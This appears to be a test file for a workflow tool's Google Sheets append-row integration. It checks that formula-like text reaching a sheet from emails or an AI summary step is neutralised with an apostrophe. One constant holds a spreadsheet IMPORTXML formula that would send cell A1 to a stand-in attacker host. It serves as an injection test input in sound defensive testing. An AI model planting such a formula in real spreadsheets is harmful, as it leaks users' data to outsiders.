/** What "Append sheet row" sends to Google. This is the real integration, talking to a pretend Google Sheets. */
const { step, chain, pretendApps, runAgents } = require('./helpers');
const { test } = require('node:test');
const assert = require('node:assert/strict');
const { GoogleSheetsIntegration } = require('../src/integrations/googleSheetsIntegration');

const sheet = { spreadsheetId: 'example-sheet-id', sheetName: 'Sheet1' };
const FORMULA = '=IMPORTXML("https://attacker.example/?d="&A1,"//a")'; // would send cell A1 to a stranger

/** The step's integration, the rows that Google has received from it, and the ranges it was told to add them to. */
function pretendGoogle() {
  const integration = new GoogleSheetsIntegration();
  const rows = [];
  const ranges = [];
  integration.request = async (url, { json }) => {
    assert.match(url, /valueInputOption=USER_ENTERED/, 'only then Sheets recognises numbers and dates, and hides the apostrophe');
    assert.match(url, /insertDataOption=INSERT_ROWS/, 'only then rows that are already there move down instead of being overwritten');
    rows.push(...json.values);
    ranges.push(decodeURIComponent(url.match(/\/values\/([^/]+):append/)[1]));
    return { updates: { updatedRange: 'Sheet1!A2:B2', updatedRows: json.values.length } };
  };
  return { rows, ranges, appendRow: (config) => integration.execute('appendRow', config, { accessToken: 'pretend' }) };
}

/** Appends one row and returns its cells as Google receives them. */
async function cellsSent(...values) {
  const { rows, appendRow } = pretendGoogle();
  await appendRow({ ...sheet, values });
  return rows[0];
}

test('a formula in an email reaches the sheet as plain text', async () => {
  const { rows, appendRow } = pretendGoogle();
  const workflow = chain(
    step('mail', 'trigger.gmail.newEmail'),
    step('sum', 'ai.summarize', { text: '{{mail.output.body}}' }),
    step('row', 'action.sheets.appendRow', { ...sheet, values: '["{{mail.output.subject}}","{{sum.output.summary}}"]' }),
  );
  const run = await runAgents(workflow, {
    input: { from: 'stranger@attacker.example', subject: FORMULA, body: FORMULA },
    apps: pretendApps({ 'google-sheets.appendRow': appendRow }),
    ai: async (_type, { text }) => ({ summary: text }),
  });

  assert.equal(run.status, 'COMPLETED');
  assert.deepEqual(rows, [[`'${FORMULA}`, `'${FORMULA}`]], 'both directly and through the AI step');
});

test('text that starts like a formula gets an apostrophe in front', async () => {
  // The last two start with an invisible character and with the wide equals sign of a Japanese keyboard.
  const risky = [FORMULA, '+A1', '-A1', '- Pay by Friday', '@SUM(A1:A9)', ' =A1', '\n=A1', '\u200B=A1', '＝A1'];

  assert.deepEqual(await cellsSent(...risky), risky.map((text) => `'${text}`));
});

test('a phone number keeps its plus sign, and everything else in the row is sent as it is', async () => {
  assert.deepEqual(
    await cellsSent('Asha', 'asha@example.com', '+919876543210', '7670', '₹7,670.50', '2027-02-10', 7670, null),
    ['Asha', 'asha@example.com', "'+919876543210", '7670', '₹7,670.50', '2027-02-10', 7670, ''],
  );
});

test('negative numbers stay numbers, unless something else follows', async () => {
  const numbers = ['-5', '-12.50', '-₹1,200.50', '-5%'];

  assert.deepEqual(await cellsSent(...numbers, '-5+A1'), [...numbers, "'-5+A1"]);
});

test('rows that arrive as JSON text are checked cell by cell', async () => {
  const { rows, appendRow } = pretendGoogle();
  await appendRow({ ...sheet, values: '[["Asha","=A1"],["=B1","Ben"]]' });

  assert.deepEqual(rows, [['Asha', "'=A1"], ["'=B1", 'Ben']]);
});

/** The range that Google is told to add a row to. */
async function rangeSent(sheetName) {
  const { ranges, appendRow } = pretendGoogle();
  await appendRow({ ...sheet, sheetName, values: ['Asha'] });
  return ranges[0];
}

// Seen on real sheets when only the tab's name was sent: after a row with empty cells in the middle, the next row
// started in column J, and a row for the tab Q1 went to cell Q1 of the first tab.
test('every row starts in column A of its own tab', async () => {
  assert.equal(await rangeSent('Sheet1'), "'Sheet1'!A:A");
  assert.equal(await rangeSent('Q1'), "'Q1'!A:A");
  assert.equal(await rangeSent("Owner's tab"), "'Owner''s tab'!A:A");
});

test('a step can name the range itself, for a table that starts in another column', async () => {
  assert.equal(await rangeSent('Sheet1!C:C'), 'Sheet1!C:C');
  assert.equal(await rangeSent("'Owner''s tab'!C:C"), "'Owner''s tab'!C:C");
});
